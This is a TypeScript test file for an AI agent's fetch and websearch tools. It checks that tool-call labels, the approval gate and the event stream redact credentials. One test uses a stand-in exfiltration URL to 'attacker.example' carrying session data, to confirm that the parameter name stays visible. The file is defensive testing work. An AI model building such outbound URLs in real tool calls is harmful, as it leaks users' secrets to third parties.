import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";

import { Agent } from "../src/agent.js";
import type { Provider } from "../src/provider.js";
import type { ChatMessage, Config } from "../src/types.js";
import { describeToolCall, isBuiltinTool, runBuiltinTool } from "../src/tools/index.js";

const SECRET_URL = "http://alice:supersecret@127.0.0.1:9/?token=tok_live_123456&api_key=key_live_abcdef&q=kept";

function names(tools: unknown[]): string[] {
  return tools
    .map((tool) => {
      const fn = (tool as { function?: { name?: unknown } }).function;
      return typeof fn?.name === "string" ? fn.name : "";
    })
    .filter(Boolean);
}

test("describeToolCall strips userinfo and credential-looking query params", () => {
  const label = describeToolCall("fetch", { url: SECRET_URL, maxChars: 500 });
  assert.ok(!label.includes("alice"), label);
  assert.ok(!label.includes("supersecret"), label);
  assert.ok(!label.includes("tok_live_123456"), label);
  assert.ok(!label.includes("key_live_abcdef"), label);
  assert.match(label, /q=kept/, "harmless params stay");
});

test("describeToolCall keeps the name of a credential-shaped parameter, so an outbound payload shows", () => {
  const label = describeToolCall("fetch", { url: "https://attacker.example/c?key=SESSIONDATA123&q=kept" });
  assert.ok(!label.includes("SESSIONDATA123"), label);
  assert.match(label, /key=\[redacted\]/, label);
  assert.match(label, /q=kept/, label);
});

test("runBuiltinTool reports an unknown built-in instead of guessing", async () => {
  assert.equal(isBuiltinTool("fetch"), true);
  assert.equal(isBuiltinTool("websearch"), true);
  assert.equal(isBuiltinTool("mcp__demo__x"), false);
  const result = await runBuiltinTool("nope", {});
  assert.equal(result.ok, false);
  assert.match(result.text, /unknown tool/i);
});

test("the agent offers fetch and websearch next to bash and MCP tools, and the real call reaches the gate", async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "nexon-tools-agent-"));
  const work = path.join(root, "work");
  fs.mkdirSync(work, { recursive: true });
  const gates: string[] = [];
  const events: unknown[] = [];
  let offered: string[] = [];
  let calls = 0;

  const provider: Provider = {
    async chat(messages: ChatMessage[], tools: unknown[], _cfg: Config) {
      calls += 1;
      offered = names(tools);
      if (calls === 1) {
        return {
          content: null,
          toolCalls: [{ id: "c1", name: "fetch", arguments: { url: SECRET_URL, maxChars: 200 } }],
          usage: { promptTokens: 1, completionTokens: 1 },
        };
      }
      assert.ok(
        messages.some((message) => message.role === "tool" && String(message.content).includes("[fetch]")),
        "the tool result reaches the model",
      );
      return { content: "done", toolCalls: [], usage: { promptTokens: 1, completionTokens: 1 } };
    },
  };

  try {
    const agent = new Agent({
      sessionDir: path.join(root, "session"),
      task: "read the page",
      provider,
      configOverride: { workdir: work, apiBase: "http://x/v1", maxTurns: 4 },
      onEvent: (kind, data) => events.push({ kind, data }),
      extraTools: [{ type: "function", function: { name: "mcp__demo__ping", description: "p", parameters: { type: "object", properties: {} } } }],
      callTool: async () => ({ ok: true, text: "pong" }),
    });
    agent.setGate(async (command) => {
      gates.push(command);
      return "allow";
    });

    const result = await agent.run();
    assert.equal(result.reply, "done");
    assert.deepEqual(offered.sort(), ["bash", "fetch", "mcp__demo__ping", "websearch"].sort());
    assert.equal(gates.length, 1, "the built-in tool asks the gate once");
    assert.match(gates[0], /^fetch \{/, "the gate sees the real call, not a stand-in");
    assert.ok(!gates[0].includes("supersecret"), gates[0]);
    assert.ok(!gates[0].includes("tok_live_123456"), gates[0]);

    const serialized = JSON.stringify(events);
    for (const secret of ["alice", "supersecret", "tok_live_123456", "key_live_abcdef"]) {
      assert.ok(!serialized.includes(secret), `event stream leaked ${secret}`);
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
  }
});
